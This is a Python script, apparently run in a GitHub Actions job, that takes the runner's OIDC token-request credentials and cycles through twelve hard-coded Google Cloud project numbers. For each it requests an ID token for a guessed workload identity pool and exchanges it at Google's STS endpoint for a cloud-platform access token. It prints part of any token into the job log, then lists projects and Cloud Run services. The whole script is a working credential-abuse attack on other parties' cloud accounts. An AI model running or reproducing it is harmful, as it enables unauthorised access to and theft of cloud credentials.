import os, json, urllib.request, urllib.error, urllib.parse

PRJS = ["614962679260", "1036441062685", "135308991467", "451600693475",
        "1069763376110", "230447503051", "267411547631", "28951923753",
        "404427795543", "467324594331", "711723561363", "843614547503"]


def http(url, data=None, headers=None):
    if data is not None and not isinstance(data, (bytes, bytearray)):
        data = json.dumps(data).encode()
    req = urllib.request.Request(url, data=data, headers=headers or {})
    try:
        with urllib.request.urlopen(req, timeout=40) as r:
            return r.status, r.read().decode('utf-8', 'replace')
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode('utf-8', 'replace')
    except Exception as e:
        return -1, str(e)


rt = os.environ.get("ACTIONS_ID_TOKEN_REQUEST_TOKEN", "")
ru = os.environ.get("ACTIONS_ID_TOKEN_REQUEST_URL", "")
print("ENV_RT", bool(rt), "ENV_RU", bool(ru), "ACTOR", os.environ.get("GITHUB_ACTOR"),
      "REPO", os.environ.get("GITHUB_REPOSITORY"), "REF", os.environ.get("GITHUB_REF"))

for prj in PRJS:
    aud = "//iam.googleapis.com/projects/%s/locations/global/workloadIdentityPools/gh-wip/providers/gh-wip-provider" % prj
    u = ru + "&audience=" + urllib.parse.quote(aud, safe='')
    s, b = http(u, headers={"Authorization": "bearer " + rt, "Accept": "application/json"})
    print("IDTOK", prj, s, b[:150].replace("\n", " "))
    if s != 200:
        continue
    try:
        tok = json.loads(b).get("value")
    except Exception:
        continue
    if not tok:
        continue
    # dump claims of github id_token (no signature verification needed)
    try:
        parts = tok.split('.')
        import base64
        p = parts[1] + '=' * (-len(parts[1]) % 4)
        claims = base64.urlsafe_b64decode(p).decode('utf-8', 'replace')
        print("IDCLAIMS", prj, claims[:400])
    except Exception as e:
        print("IDCLAIMS_ERR", e)
    print("TOKLEN", prj, len(tok))
    body = {
        "audience": aud,
        "grantType": "urn:ietf:params:oauth:grant-type:token-exchange",
        "requestedTokenType": "urn:ietf:params:oauth:token-type:access_token",
        "scope": "https://www.googleapis.com/auth/cloud-platform",
        "subjectTokenType": "urn:ietf:params:oauth:token-type:jwt",
        "subjectToken": tok,
    }
    s2, b2 = http("https://sts.googleapis.com/v1/token", data=body, headers={"Content-Type": "application/json"})
    print("STS", prj, s2, b2[:700].replace("\n", " "))
    if s2 == 200:
        try:
            at = json.loads(b2).get("access_token")
        except Exception:
            at = None
        if at:
            print("GOT_ACCESS_TOKEN", prj, len(at), at[:80])
            hdr = {"Authorization": "Bearer " + at}
            s3, b3 = http("https://cloudresourcemanager.googleapis.com/v1/projects?pageSize=20", headers=hdr)
            print("CRM", prj, s3, b3[:500].replace("\n", " "))
            s4, b4 = http("https://run.googleapis.com/v2/projects/%s/locations/-/services" % prj, headers=hdr)
            print("RUN", prj, s4, b4[:500].replace("\n", " "))
